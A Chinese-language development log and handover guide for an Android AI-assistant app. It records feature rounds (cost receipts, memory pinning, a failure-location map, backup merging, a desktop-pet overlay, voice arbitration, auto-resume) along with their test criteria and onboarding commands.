「take 返回 Undone」），变异组 `undo` 八条全部 CAUGHT（第一条变异还 SURVIVED 过一次：
把守卫放在「旧窗口已置 DISCARDED」之后，等于没变异——改成「只在 current 为空时赋值」才真正
模拟出「新动作不顶旧窗口」）。harness 基线 185 → 186。
**未做**：对话页的一次性气泡（agent 写完的那一刻还没有按钮，用户得自己到编辑器/备份页撤）；
设置类改动的旧值回滚；跨会话撤销。

**2026-12-10 第七轮**：总表 §11.21.5 成本可见的第一半——一回合一句话的小票。

`core/agent/RunReceipt.kt`（零 Android）：回合结束后对话页顶部出现一条细条
「这轮 3 步 · 41 秒 · 约 0.05 元 · 2.1 MB」，点「知道了」消失。数据从已有的
`Assistant.usage` 与工具卡来，没有新采集。

**只报三样，电量不报。** 不是没做完，是不该猜：同一段 CPU 时间在亮屏/息屏、大小核、
5G/WiFi 下的耗电差三四倍，写一个「6%」出来看着专业，其实是把拍出来的数字当测量值，
而用户会拿它做「值不值」的判断。流量是字节数（截图 base64 长度），能实测，量级可信。

**沉默是功能。** 门槛写死在 `shouldShow`：2 步 / 20 秒 / 1 分钱，任一满足才说。
每句闲聊都弹「1 步 · 3 秒 · 不到 1 分钱」，三天就会被条件反射地无视，
等真出现「这轮 0.8 元」时也看不见。

三处「说错」比「不显示」更坏，各有判据与变异（`receipt` 组六条全 CAUGHT）：

1. 未知价格按 0 算 → 说成「不到 1 分钱」，用户以为白用。未知 ≠ 免费。
2. 忘乘 7.2 汇率 → 0.27 美元写成 0.27 元，差七倍，数字看着完全正常。
3. 没记到耗时写「0 秒」→ 被读成瞬间完成。

反过来还有一条：**算不出钱不等于没花钱**。没牌价的模型只要用了 tokens 就必须出现，
并写明「费用未知（模型名 没有牌价）」——把「不知道」静默掉，比说未知更误导。

判据：15 条单测 + 14 条 harness（整句端到端），变异 `receipt` 组六条全捕获，
harness 基线 186 → 187。
**未做**：① 两档报价——要先有「快 / 稳」两条执行路径才谈得上，现在硬编两个数字就是编；
② `regenerate` 路径暂不报（用户主动重来时同样花钱）；③ 电量归因。

**环境（非代码）**：`Deploy Docs to Pages` 在 c569fdc 上失败一次（步骤 `Deploy to GitHub Pages`），
紧接着 0f315fa 上又 success——是瞬时失败，不是配置问题，不用管。

**已出包 1.992**（24,725,301 字节，`-PnoNative=true`：不含 llama.cpp，本地推理不可用，
验界面与撤销/小票够用；正式包以 CI 的 Release 为准）。

**2026-12-10 第八轮**：总表 §11.21.6 记忆所有权——补上「标永远别忘」。

先说结论：**看 / 改 / 导出早就在了**（记忆页有图谱与列表两种看法、详情全文、编辑内容/重要度/标签、
忘掉、清空、导出 Markdown）。真正缺的是「改」里的第三项：`pinned` 从 §11.5 起就参与三条规则——
不进时间衰减、容量满时不被淘汰、新事实冲突时不覆盖——但**只有写入那一刻能钉**。
用户看着一条早就存在的记忆（「身份证放第二个抽屉」），界面上没有任何入口把它变成「永远别忘」。
数据层有这条路、界面没有入口，等于没有。

补了两处：

- `MemoryStore.setPinned(id, pinned)`：钉 / 解钉，落盘，返回是否命中；
- 详情卡加「永远别忘 / 取消置顶」，meta 行最前面显示「永远别忘」。

三处语义刻意钉死，每处都能写歪且不报错：

1. **钉住不复活已失效的条目**。用户要的是「别再拿它回答」，不是「重新用它」；
   复活等于把一条被推翻的旧事实又塞回检索。要复活走编辑（改内容 = 重新确认）。
2. **重复钉同一边不改 `updatedAt`**。否则点两下它跳到列表最前，用户看到的是
   「我什么都没改，它却动了」。
3. **不存在的 id 必须返回 false**。否则界面不提示、不刷新，用户以为钉住了，
   下次淘汰时它照样消失——这是最典型的「装成功」。

判据：7 条单测 + 6 条 harness（全部走真实临时目录，验的是「重开之后仍钉着」，
不是「内存里是 true」），`mempin` 组五条变异全捕获（不落盘 / 照样被顶掉 / 顺手复活 /
假成功 / 幂等刷新时间），harness 基线 187 → 188。

写变异时又踩了一次老坑：`expect` 必须是**测试名前缀**，我写「钉上之后读盘仍在」，
而测试名是「默认不钉，钉上之后读盘仍在」，前缀对不上，门禁判 PARTIAL——
看着像「变异没被捕获」，其实是登记写法不对。手工把源码改坏、跑一遍单测确认
真的红了，才定位到是 expect 的问题。

**未做**：批量钉、按钉住状态筛选、钉住条目与冲突的提示（现在冲突时是「两条并存」，
用户不知道自己有一条被钉住了）。

**2026-12-10 CI 修复**：`AgentLoggerClearTest > 清空会删掉历史日志文件` 在 CI 上红了一次，
本地与随后连跑三次都绿——是**测试的竞态**，不是产品缺陷。

原因：`init` 之后那条「日志目录已就绪」是异步落盘的。测试 `setUp` 里 `sleep(50)` 后 clear 一次，
正常机器上够用；CI 上这次写入迟到，落在 clear 之后，于是测试里 `clear()` 删掉了 4 个文件，
而断言写死「等于 3」。红的是「异步迟到了一毫秒」，指向的却是产品代码——最容易把人带偏的那种红。

改法：先记下此刻真实的文件数 `before`，断言 `deleted >= before`，再断言目录真的空了。
原来的 bug（只删当天文件）仍然会被抓住：删除数小于 before 就红，历史还在也红。
写死具体数字在这里没有价值——文件数是测试自己造的，不是产品的约定。

**2026-12-11 第九轮**：总表 §11.21.2 坑地图——键里补包名，两个 App 的「确认」不再是同一个坑。

上一轮在总表里留了一句「已知局限」：位置键没有包名，微信和淘宝里的「确认」会并成一条坑。
坏处不是多记几次，是**预警指错门牌**——用户在淘宝点「确认」时被告知「这里历史上错过 5 次」，
而它其实是在微信里错的。用户一旦发现提示说的是别处，就会学会忽略全部提示。

数据源早就有了：`DeviceContextStore.foregroundPackageFresh()`（带 60 秒新鲜度，为审批日志做的）。
缺的只是接进位置键。现在：

```
com.tencent.mm/ui_tap#确认
com.taobao.taobao/ui_tap#确认
```

四条口径，每条都能写歪且不报错：

1. **只拼碰屏工具**（`ui_*` 前缀）。`write_file` 的坑与前台无关，拼上去会让同一路径在切了
   App 之后变成两个坑；`app_launch` 也不拼——它失败时前台还是**启动前**那个应用，
   拼上去等于把坑记到别人家门口。
2. **只用新鲜包名**。`DeviceContextStore` 的窗口事件在部分 ROM 上会丢，一个几分钟前的包名
   配上一个刚才的失败，会让坑长在用户早已离开的 App 上。超过 60 秒就拿不到，键退回老形态。
3. **脏包名当没有**。包名来自窗口事件，可能拿到类名或换行；用「两段点分、≤128、无空白」
   校验，不合格就退回不带包名的键——宁可少一个维度，也不让脏串把键撑坏。
4. **自家包名不记**。前台是北辰自己的对话页/悬浮球时，点到的是我们的按钮，与用户的 App 无关。

**两处时序陷阱，都只在真机上才会现形，所以只能靠判据钉：**

- **超时路径必须复用调用发起时的位置键**。写工具预算 600 秒，等回来时用户早切走了；
  在这里重新算 `PitSite.of(...)` 会把「在微信里点确认超时」记成「在淘宝里点确认超时」。
  `site` 在 `executeInner` 开头算一次，`timeoutOutcome` 收参数而不是自己算。
- **查询绝不跨 App 回退**。带包名的键查不到时，不拿别的 App 的同一文案顶账，也不拿
  升级前的无包名老键顶账。预警宁可不响，也不能指错门牌。

代价写在明处：**升级前攒的坑没有包名，拿到包名之后查不到了，等于重新攒。** 那些记录
无法归属到任何一个 App，硬拿来用就是上面那个「指错地方」；拿不到包名时（事件丢了、
超过 60 秒）仍按老键查，老记录继续有效。

判据：7 条 `PitSiteTest`（包名拼法、脏值、自家过滤、大小写、兼容默认参数）+ 2 条
`PitBookSiteTest`（两个 App 各自计数、不跨 App 顶账）+ 6 条 harness（其中两条读
`ToolExecutor.kt` 源码，钉「超时不许重算」与「包名必须真传进 `of`」——这两条改坏了
不会报错，只会让坑记到错的 App）。`pit` 组新增四条变异（包名不拼 / 文件类也拼 /
脏包名照拼 / 自家界面也记），9 条全 CAUGHT。

**未做**：① 页面特征——同一个 App 里「首页的确认」与「支付页的确认」仍是同一个坑，
要工具返回页面标识，而 `ToolExecutor` 只在单次调用里拿得到结果，属数据源问题；
② 坑图的用户界面——现在只有落盘与拦截文案里的预警，没有一页能看「我最常踩哪些坑」。

**环境（非代码）**：沙箱恢复后 `GIT_SSL_CAINFO` 指着的 `/etc/zeroproxy-tls/ca-bundle.pem`
不见了，`git push` 直接报 CA 错。换 `/tmp/ca-bundle.pem` 即可（同源、已存在），
另一套 `/certs/ca/cert.pem` 会报 `certificate verification failed`。已记进
`docs/ops/沙箱网络与GitHub通道说明.md` 坑 20。

**下一步**：**真机手测**——按 `docs/qa/真机矩阵-v1.md` 的
**I1–I3**（桌宠审批卡，2026-11-18 新增，最优先）→ **H5**（锁屏拦截）→ P11/P12/P13/P14
里带保留的那几条。代码层面已闭环；**唤醒词仍然建议不做**（spec §12.1 的账：
1–3% 电量/小时 × 未知用量），磁贴是它的替代入口。剩余项的完整清单在
`docs/ops/DEVICE-VERIFICATION-PENDING.md`。

2026-11-17 深夜在一台云 Linux（x86_64 模拟器，API 30）上补跑了一轮端到端：
构建、146 个 runner、桌宠服务 + 悬浮窗 + 通知、对话 → 落盘 → 杀进程 → 回放 → 清空，
全部跑通；并抓到「冷启动必闪退」——`startForegroundService` 的 5 秒窗口撞上首帧渲染，
详见 §3.12。模拟器给不出的仍是省电策略、键盘高度、磁贴添加、ASR 时延。

---

**2026-12-11 第十轮**：总表 §11.21.2 后半——坑图终于有一页能看（第九轮记的「未做②」）。

坑图从 12-09 起一直在记，但用户一次也没见过它：记录只落在 `files/pits/pits.json`，
唯一露脸的地方是熔断时那句预警。**数据攒了却没人看得见，等于学会了但不说**——
和成本小票（§11.21.5）是同一个毛病：那边是话说错了，这边是话都没说。

新页在「设置 → 数据 → 踩过的坑」。三个文件分工：`core/pit/PitDigest.kt` 只管翻译
（纯函数，JVM 可测）、`ui/PitScreen.kt` 只管排版、`app/pit/PitStore.kt` 只管单例。

```
微信                          3 处 · 共错过 11 次
  点了「发送」      没找到那个按钮 · 错过 9 次 · 上次 2 天前   [会提醒]
  点了「确认」      等太久没反应   · 错过 2 次 · 上次 5 小时前
通用
  改文件            没有权限       · 错过 99 次 · 上次 刚刚     [会提醒]
```

四条口径，每条都对应一种「不报错、只是读着不对」的坏法：

1. **按应用分组，组内按次数降序**。平铺成一张跨应用大榜看着爽，但用户点不进去、
   也不知道该去哪修；分组之后每一组都对应一个他能打开的应用。
2. **「通用」组永远排最后**。99 次的 `write_file` 顶到最前，而它归不到任何 App，
   第一屏全是废信息。排序键是「有没有包名」优先于「次数」。
3. **不显示原始 code，但要翻译**。`click_not_found` → 「没找到那个按钮」；
   未知码**原样露出**，不统一成「出错了」——后者会让所有不同原因看起来像同一个问题，
   用户没法判断要不要管。
4. **坐标说成「屏幕上的某个位置」**。「点了「@500,1200」」用户既看不懂也不知道是哪个按钮；
   资源 id 说成「一个没名字的按钮」。

还有一条是结构性的，跟措辞无关：**页面与对话页必须共用同一个 `PitBook` 实例**。
`PitBook` 是「整表读进内存 + 每次改动整表写盘」，两个实例就是两份构造时的快照——
用户点了「忘掉」清空落盘，下一次对话页记坑时把它整表写回，**清了没用，且不报错**。
所以有 `PitStore` 单例，harness 里两条读源码的判据钉死「页面不许自己 new」
「对话页也必须走单例」。

**被机制抓到的一次漏登记**：`PitStore` 是带可变成员的 `object`，第一次跑全量 harness
时 `run-appgraph-verification.sh` 的 B4 直接红——「漏登记：['PitStore']」。这正是那份
清单存在的理由：新增一个全局通道，没有人会记得去 grep。补登记之后 C3 又红了一次，
因为我在 KDoc 里写了 `AppGraph.resetAll()`，被它的「resetAll 只在清单内部被调用」
当成了真调用——改措辞即可。两次都不是产品缺陷，但都不该由人肉记住。

一个顺手修掉的东西：`age()` 里原来有个 `if (d < 0) return "刚刚"` 的时钟回拨守卫，
但负数本来就落进 `min < 1`，这个分支**永远杀不死**——写变异时必然 SURVIVED。
删了，理由写进注释：一个「写了但没人验证」的守卫看着更安全，实际只是让门禁多一条
假记录。

判据：12 条 `PitDigestTest` + 11 条 harness（其中 3 条读源码：单例、路由分支、
设置页入口——「页面写了但进不去」这个项目已经犯过几次，第一个真实守卫就曾在
`productionSeams` 里零调用）。`pitdig` 组 6 条变异（通用组插队 / 未知原因吞掉 /
坐标原话 / 小时当天换算 / 未知应用 / 徽章门槛脱钩）全 CAUGHT，每条只红 1 条。
harness 基线 188 → 189。

**未做**：页面特征——同一个 App 里「首页的确认」与「支付页的确认」仍是同一个坑，
要工具返回页面标识，属数据源问题。坑图这一条线到这里只剩它。

---

**2026-12-11 第十一轮**：总表 §11.21.8——跨设备，一台学会两台会用。

这一条原本只有原理（能带什么、不能带什么），没有落地。查的时候发现一个更基础的
缺口：**备份里根本没有坑图**。用户换机最自然的动作是「导出备份 → 新机恢复」，
而这个 ZIP 里有会话、记忆、提示词、模型档案、Key 池，唯独没有 12-09 起攒下的
失败位置。于是「一台学会，两台会用」实际是「换台机器从零学」，而且他不会知道
自己丢了什么——**坑是暗的，丢了不响**。

但直接把 `pits.json` 塞进包里也不行。坑图存着三种锚点，只有两种跨机器成立：

```
#确认       文案      成立（同版本 App）
#@btn_ok    资源 id   成立（与分辨率无关）
#@500,1200  坐标网格   不成立（分辨率/密度/刘海一变，这格就是别的按钮）
```

带一批坐标过去，坏处不是「多记了几次」，是**预警指到不存在的地方**：用户按提示
去点，点到的是别的东西。这比什么都没带更坏——空白至少不误导。

所以判据按**锚点**判，不按工具判。`ui_tap` 两种都可能落，按工具一刀切会把最值钱的
那类（「这个『确认』会扣款」）一起丢掉。

四条口径，每条对着一种「不报错」的坏法：

1. **坐标不带，资源 id 要带**。只看 `@` 不看逗号 → 连 `@btn_ok` 一起丢。
2. **合并是次数相加，不是取较大值**。A 机 2 次 + B 机 1 次 = 2 次，永远差一次到
   「3 次就提醒」；取本机值则等于「导入等于没导」。
3. **最近一次跟着时间更新的那一边走**。无脑取导入方 → 对方时钟快几小时，
   本机更新的记录被改成旧的，「上次」从此说不准。
4. **未来时间夹到现在**。对方时钟快 3 天 → 页面上是负差值，`age()` 说「刚刚」，
   用户以为刚踩过（其实那是另一台机器的时间）。

还有一条是数据语义，比措辞重要：**坑图合并，会话与记忆覆盖。** 会话/记忆是同一份
文档的两个副本，合并会造出用户没写过的内容；坑图是两台机器**各自积累**的经验，
覆盖会把本机这份抹掉。这句话进了 `BackupManifest.pitCount` 的注释，也进了恢复
确认框——不然用户看到本机原有的坑还在，会当成「恢复没生效」。

顺手修掉一处与实现相反的文案：设置页「数据」组写着「导出含 API Key，请勿外传」，
而 F6 之后 Key 早已不进包。**说反了比不说更坏**：用户会因为怕泄漏而不敢备份。

判据：12 条 `PitPortabilityTest` + 4 条 `BackupPitsTest` + 10 条 harness
（端到端：A 机记录 → 打包 → B 机读包 → 合并 → 问「要不要提醒」；另两条读源码钉
「导出必须经 `portable()`」「恢复必须 `mergeAll`」）。`pitport` 组 8 条变异全 CAUGHT
（PP1 连红 3 条，是一因三果，不是靶向偏了）。harness 基线 189 → 190。

**未做**：偏好与完成判据的可携带（偏好跟着备份走但形态是整份档案，换机要重填 Key；
完成判据还没有独立数据层）、自动同步（现在要手动传一个文件）、页面特征。

---

## 1. 上手三条命令

```bash
git clone https://github.com/Kdkdmwnwdkd/Polaris.git && cd Polaris

# ① 全量验证（约 12 分钟，必须看到 FAIL=0）
bash scripts/qa/run-all.sh > /tmp/qa-full.log 2>&1; echo "exit=$?"
grep '^==== 汇总' /tmp/qa-full.log

# ② 门禁（6 项，必须 GATE PASS）
bash scripts/qa/gate.sh /tmp/qa-full.log
```

**判据**：`exit=0`、汇总行 `PASS=147 SKIP=0 XFAIL=0 FAIL=0`、`GATE PASS`。
只要有一条不满足，先修环境（见 §5），**不要**当成「代码坏了」去改代码。

---

## 2. 最近这三轮到底做了什么

### 2.1 三个接缝 + 守卫链（`core/agent/`）

目的：让「用户消息进来」「工具要执行」「助手话说完」这三个点可被外部改写，
而不用去改 1500 行的 `RealAgentLoop`。

| 文件 | 行数 | 要点 |
|---|---|---|
| `ToolGuard.kt` | 151 | `GuardDecision` 只有 `Abstain` / `Deny`，**故意没有 Allow**——守卫只能拦，不能放行，所以「忘写守卫」不会变成安全漏洞 |
| `AgentSeams.kt` | 200 | 用户消息中间件是 waterfall（可短路成 `Handled(reply)`）；助手监听是 parallel（1.5s 上限，异常隔离）；`AgentSeams.NONE` 首行短路零分配 |
| `SeamDeny.kt` | 52 | 被拒绝的调用落成一个正常的 `Completed` 回合，复用既有 `toolMessageOf` / `tool.end` / `settled`，UI 不用改 |
| `RealAgentLoop.kt` | +35 | 纯接线。守卫挂在 **loop 层**而不是 executor 层——executor 是可替换的 |

### 2.2 语音仲裁（`core/voice/` + `app/audio/`）

目的：解决「谁在用麦克风」和「现在能不能打断」，这两件事以前散在各处、各自为政。

| 文件 | 行数 | 要点 |
|---|---|---|
| `MicClaim.kt` | 245 | 单一持有者；优先级 `Capture(3) > Speak(2) > Wake(1)`；`AudioLease` 带单调 id，**释放只认 id 不认持有者**（防迟到释放误伤新持有者）；`ExternalBusy`（别的应用在录音 / 通话中）一票否决但**不算持有者**，只拆 Wake 不拆 Capture |
| `InterruptPolicy.kt` | 176 | 纯函数：`Activity(turnRunning, speaking) × Source(Voice/Text/Wake/Pet)` → `Accept` / `AcceptAfter` / `Reject`，恰好三态。判据：唤醒词的语义是「我在听」不是「重来」，所以不打断有副作用的回合；播报时拒绝唤醒（防自激） |
| `VoiceArbiter.kt` | 207 | Android 侧装配。录音探测用「自己是否持有 Capture」近似排除自己——`AudioManager.getClientUid()` 是 @hide，SDK 里调不到 |
| `TextSpeaker.kt` | +90 | 补 `stop()` 与 `speaking: StateFlow<Boolean>`；按 utteranceId 比对，防 FLUSH 后旧 `onDone` 误判 |

接线改动：`ChatViewModel` +109（`beginVoiceCapture` / `endVoiceCapture` / `send()` 仲裁分支）、
`ChatScreen` +65（语音输入过仲裁、运行中也能发）、`GenerationRunController` +24（`cancelAndWait()`：
裸 `cancel()` 之后 finish 还没跑完，owner/running 仍是旧值）。

### 2.3 两份调研（`docs/research/`）

- `10-agent-mechanisms-2026-11-13.md`：14 个项目的机制库，7 个读过源码，标 `[码]`/`[档]`/`[述]`
- `11-deepseek-harness-2026-11-13.md`：DeepSeek Harness 拆解（Cordis 五概念、五种事件分发、单调守卫、pre-step 不消耗 step）
- `12-on-device-feasibility.md`：16 个项目按「端上 / PC 侧 / 纯桌面」重分类，六条硬约束

---

## 3. 桌宠（一期 11-13 骨架 / 二期 11-14 语音 / 三期 11-14 一键唤起，等真机验证）

**完整设计在 [`docs/specs/desktop-pet-spec-v1.md`](docs/specs/desktop-pet-spec-v1.md)，先读它，别重新设计。**
「开工顺序」保留原文（它解释代码为什么长这样）；一期实现见 §3.3 表 + spec §10，
二期见 §3.6 + spec §11，三期见 §3.7 + spec §12。

### 3.1 目标与验收

让 App 从「打开才存在的助手」变成「一直在桌面上的小东西」：悬浮、可拖、点一下说话、说完会朗读。

**一期验收**（模拟器即可）：能看到桌宠 → 能拖 → 松手吸附屏幕边缘 → 点一下问「现在几点」
→ 拿到回答并听到 TTS → 关掉开关后彻底消失（进程、通知、悬浮窗都不留）。

### 3.2 起步顺序（别跳）

1. **先做「能显示、能拖、能关」**——`PetOverlayService` + `WindowManager` + `ComposeView`。
   这一步只验证一件事：悬浮窗在你目标 ROM 上不被杀。跑通了再往下。
2. **再接 Agent**——`PetAgentSession` 直接实例化 `RealAgentLoop`（先例：`SubAgentRunner.kt:97`
   在无 UI 场景下就是这么起 loop 的）。
3. **最后接语音**——最容易卡住，且最不影响骨架验证。

### 3.3 要新增/改动什么

```
新增  app/.../pet/PetState.kt             开关意图 + 运行态（AppGraph 第 26 条）
      app/.../pet/PetOverlayService.kt    前台服务 + WindowManager（TYPE_APPLICATION_OVERLAY）
      app/.../pet/PetOverlay.kt           ComposeView + 手工挂三个 owner + 拖动吸附
      app/.../pet/PetPanel.kt             形象（位图 + Canvas 叠光晕）+ 气泡 + 输入 + 语音入口
      app/.../pet/PetAgentSession.kt      独立轻量会话（最小只读工具表）
      app/.../pet/PetVoice.kt             语音输入（SpeechRecognizer 直连 + 仲裁 + 超时）
      scripts/qa/run-desktop-pet-verification.sh   39 条守卫（A–H 八段）

改动  AndroidManifest.xml                 注册 service（foregroundServiceType=specialUse）
      app/ui/SettingsScreen.kt            「桌面助手」组：总开关 + 悬浮窗/麦克风引导 + 未运行重试
      app/AgentKitApplication.kt          PetState.sync（只读盘，不启服务）
      app/MainActivity.kt                 onResume 补启动
      app/AppGraph.kt                     登记 PetState
复用  audio/AudioGraph.kt                 取进程级 TTS（`speaker(ctx)`）与仲裁器（`arbiter(ctx)`）；
                                       **不要 new TextSpeaker**，否则桌宠与主界面各有一个引擎，
                                       叠音且「唯一持有者」失效
      core/agent/RealAgentLoop.kt         直接实例化
      core/AppScope.kt                    [io] 上下文
      core/text/SpeechLogic.kt            识别结果清洗（与对话页共用同一套规则）
```

### 3.4 三条必须知道的约束

- **不要复用 `ChatViewModel`**：3625 行、绑 Activity 生命周期。屏幕侧虽然已经被 r14 收窄成
  30 个 `@Stable` 窄接口，但 ViewModel 本身仍活在 Activity 里；悬浮窗活在 Service 里，没有 Activity。
- **桌宠与主界面是两份独立会话历史**。一期不做同步（做同步要多 2 天，还要处理并发写）。
- **`SYSTEM_ALERT_WINDOW` 已声明但无实现**（`AndroidManifest.xml:31`），只需引导用户手动开启，不要新增权限申请。

### 3.5 三个拍板事项的结论（spec §4）

1. **形象**：已定，且**已换过一次**（2026-11-18）。一期是 `PetPanel.kt` 里 Canvas 自绘的
   84dp 方块（零素材，用来先证明窗口能活）；现在是重绘的位图
   `res/drawable-nodpi/pet_avatar_{open,blink}.webp`（384²，各约 28KB），窗口 96dp。
   换形象只动 `PetBody()` 一个 Composable，窗口与状态层没改——一期把它拆出来就是为了这一步。
   细节与取舍见 `docs/ops/桌宠形象-2026-11-18.md`。
2. **唤醒词**：一期二期都**不做**。常驻麦克风约 1–3% 电量/小时，先证明有人用。
3. **历史是否互通**：**不通**。桌宠定位「随手问一句」，历史只在内存里，进程死了就没。

### 3.6 二期语音（2026-11-14 落地）

**手势变了**：长按形象从「弹菜单」改成「开始听」，菜单挪到气泡标题栏的「⋯」。
真机清单 P11-7 已同步改口。理由见 spec §11.3——「长按说话」是最自然的那个动作，
放进二级菜单会让主路径变成三步。

**没有「松手结束」**：说完由引擎的静音判定收尾，句子中间的停顿不会被切断；
想提前结束就点气泡里的麦克风（toggle）。第一版写成「按住说话、松手结束」，
被 CI 拦下——Compose 的 `AwaitPointerEventScope` 是 `@RestrictsSuspension` 的，
`awaitEachGesture` 里不能调 `coroutineScope`/`launch`/`delay`，也就起不了计时器、
拿不到抬手事件。这一条值得记住，它看起来完全能编译。

**四个必须知道的约束**（都在 `PetVoice.kt` 的类注释里）：

1. **状态只在主线程改**。录音线程（`asr-capture`）的回调一律 `handler.post` 回主线程，
   再动 Compose 状态与 `onText`。
2. **一次只有一个会话，用完就拆**。`active` 之外再按一次直接忽略；`LocalSpeechInput`
   每次新建、收尾即 `cancel()`，不复用。
3. **必须有超时**。20s 硬上限（`HARD_TIMEOUT_MS`），录音层另有 30s 上限
   （`LocalSpeechInput.MAX_MS`）。`stop()` 之后**没有**另设「等结果」的宽限——收尾只等
   一次 decode。（原文写的是「20s 硬上限 + 5s 结果等待」，那是 11-14 系统识别器版本的账；
   11-16 删掉那条路时，宽限也跟着没了。）
4. **必须走仲裁**。`beginCapture` 成功即意味着播报已停——不要自己先调 `stopSpeech()`，
   互斥是仲裁的结果，不是调用方的义务。

**没有做 whisper**。原计划「快路失败回落 whisper.cpp（tiny 75 MB）」，实际没做：
NDK 编译会让 24 分钟的 CI 翻倍，APK 从 35 MB 涨到 110 MB，而收益只覆盖「没有识别服务」
和「无网络」两种场景。回落点留在 `PetVoiceInput.start()` 里 `isRecognitionAvailable` 那个分支上，
将来要做只换那一处。

**一个将来必踩的坑**：`targetSdk = 28` 时 Android 14 的「前台服务类型必须匹配能力」检查
不生效，所以 `specialUse` 却录音不会崩。**一旦 targetSdk 提到 34**，必须改 manifest 的
`specialUse|microphone` + 动态 type（无 `RECORD_AUDIO` 时不能带 microphone 位，
否则抛 `SecurityException`）。完整写法见 spec §11.5。

### 3.7 三期「一键唤起」（2026-11-14 落地，替代唤醒词）

**唤醒词没做，而且建议继续不做。** 账很简单：常驻麦克风 + 关键词检测 1–3% 电量/小时，
模型给 APK 加 42 MB（Vosk 中文）或要自己训练（Porcupine 中文词），还要解决麦克风独占；
换来的只是「不用点两下」。真实用量为零之前，这笔投入注定是负资产。

**替代方案**：把「叫它出来」摊到三个入口——桌面上的小球（一期就有）、
通知栏的「说一句」、快捷设置的「北辰」磁贴。零常驻、零新权限、零依赖。

关键实现四处：

| 位置 | 做了什么 | 为什么不能省 |
|---|---|---|
| `PetTileService` | 磁贴；锁屏走 `unlockAndRun` | 锁屏上直接开麦等于绕过用户确认 |
| `PetOverlayService.ACTION_LISTEN` | 唯一入口，`listen()` 统一收口 | 三条入口各自拼启动逻辑迟早分叉 |
| `PetState.start(ctx, action)` | action 随启动意图一起下去 | 先 start 再补一条 intent，中间服务可能已自退 |
| `PetOverlayHost.beginVoice()` | 空闲→展开+听；在听→收尾 | 语义与气泡里的麦克风按钮完全一致 |

**三个「看起来做了、其实没做」的坑**（守卫 `[I]` 段 12 条钉住）：

1. **只把桌宠叫出来、没开始听**（I8）。漏传 action 时磁贴会把小球叫到桌面上，
   然后一声不响地等着——用户张着嘴以为坏了。
2. **系统重建服务时偷偷开麦**（I7b）。`START_STICKY` 重建的 `intent` 是 null，
   若在 `onCreate` 里无条件 `beginVoice()`，用户从没点过任何东西也会开始录音。
3. **展开就弹键盘**（I10）。二期那句「`LaunchedEffect(Unit)` 只跑一次不会抢焦点」是错的：
   收起态压根不组合 `BubbleCard`，展开是全新组合。现在由 `autoFocusInput` 受控。

**一个刻意的设计**：关掉桌宠开关后点磁贴会把它重新打开。磁贴的语义是「叫它出来」，
不是「开关」。想彻底安静，把磁贴从面板上移除。

### 3.8 自动续跑（2026-11-14 落地）

`AgentRunService` 早就有了，但它只防「系统回收」，防不了「进程真被杀」。
被杀之后旧行为是「不失忆，但也不自己动」：落盘运行态、冷启动对账、续跑上下文、
孤儿调用提示全都有，**只差最后一步没人推**——用户得自己打两个字「继续」。

现在冷启动会**替用户发这句「继续」**。关键设计：

| 位置 | 做了什么 | 为什么不能省 |
|---|---|---|
| `core/agent/AutoResumePolicy.kt` | 判定表：11 种理由 → 三态（跑 / 只提示 / 静默） | 每次判定都对应一次真实请求；纯函数才能被 harness 逐条断言 |
| `ChatViewModel.autoResumeIfPossible` | 取状态 → 裁决 → 代发「继续」 | 复用 `send()`，续跑上下文/历史/前台服务/落盘/打断仲裁一个都不用重写 |
| `runStateReady`（Deferred） | 把「对账结论」从第 991 行的 init 搬到类体末尾那个 init | 前者跑在 IO 线程，会读到还没初始化的 `_activeConversationId`——2026-11-09 模拟器 NPE 就是这么来的 |
| `AgentRunState.autoResumeAttempts` | 熔断计数，随状态落盘 | 不落盘则每次冷启动归零，「一跑就被杀」的任务会被无限自动重试 |

**两个必须记住的性质**：

1. **它是重放，不是恢复执行栈。** 进程死了，协程的函数帧早就没了；能恢复的只有
   已落盘的对话历史。所以它**可能重复已完成的副作用**——靠既有的 R1 孤儿调用提示兜底
   （那段提示会照样注入这一轮，因为走的同一个 `send()`）。
2. **只在当前会话自动跑**，不自动切会话；没有模型、会话被删、中断超过 24 小时都不跑，
   只给一句说明为什么。

验证：`scripts/qa/run-auto-resume-verification.sh`（11 条结构 + 39 条行为，
含端到端模拟「续跑→被杀→再续跑」两轮后第三轮必须停手）。
真机三条见 `docs/ops/DEVICE-VERIFICATION-PENDING.md` 的 P14——它们只验**触发时机**。

### 3.9 收尾三处（2026-11-17 修）

真机验证前先把「不会崩、但用户会觉得功能坏了」的三处收掉。守卫在
`run-desktop-pet-verification.sh` 的 `[J]` 段（J1–J5，含反向变异验过）：

| 现象 | 根因 | 修法 |
|---|---|---|
| 关掉桌宠，回答还在念 | `hide()` 只拆窗、`scope.cancel()`；TTS 是进程级单例，已经交给引擎的音频停不下 | `hide()` 里 `AudioGraph.arbiter(context).stopSpeech()`（顺带释放播报租约） |
| 设置页说「运行中」，屏幕什么都没有 | `show()` 无返回值，`addView` 失败只打日志；服务照样 `markRunning(true)` | `show(): Boolean`；服务只在 true 时报运行态，失败即 `stopSelf()` |
| 转个屏桌宠就找不回来 | 窗口坐标是绝对像素，`screenSize()` 只在 show / 拖动时读 | Service 重写 `onConfigurationChanged` → `PetOverlayHost.onScreenChanged()` 按新尺寸重新贴边 |

三条都不改分层边界（`arch-baseline` 未动）。第三条只在旋转 / 折叠场景出现，但出现就等于
丢功能——服务还在跑、通知还在，磁贴再点也只是「服务已经在跑」。

### 3.10 架构方案 P0 落地（2026-11-17）

`docs/architecture/AICoding-架构方案-v3-2026-11-17.md` 的 P0「止血」五项全部落地。
共同点：**都落在既有文件内，不新增模块，`arch-baseline` 不动**。

| # | 动作 | 落点 | 守卫 |
|---|---|---|---|
| 1 | 接缝真接上：`productionSeams` 从零调用变成主界面 + 桌宠各一处 | `ChatViewModel`（loop 的 `seams=`）、`PetAgentSession` | `run-agent-seams-verification.sh` A8–A10 |
| 2 | 审批预览与判定同源（`take(500)` → 保头保尾 2000 字符） | `core/agent/ApprovalPreview.kt`、`ChatViewModel.requestApproval` | E1–E3（行为） |
| 3 | 出站守卫 `EgressGuard`：本回合读过文件/屏幕/shell 后，`web_search` 必须人确认 | `core/agent/EgressGuard.kt` | D1–D7（行为） |
| 4 | 主界面朗读并入 `AudioGraph.arbiter`（原来自建第二个 `TextToSpeech`） | `ChatScreen.TtsController` | `run-voice-arbiter-verification.sh` A17–A18 |
| 5 | 桌宠「停」+ 关闭保留会话 | `PetPanel`、`PetOverlayHost`、`PetConversation.kt` | `run-desktop-pet-verification.sh` K1–K5 |

**三个取舍，写清楚免得后人重踩：**

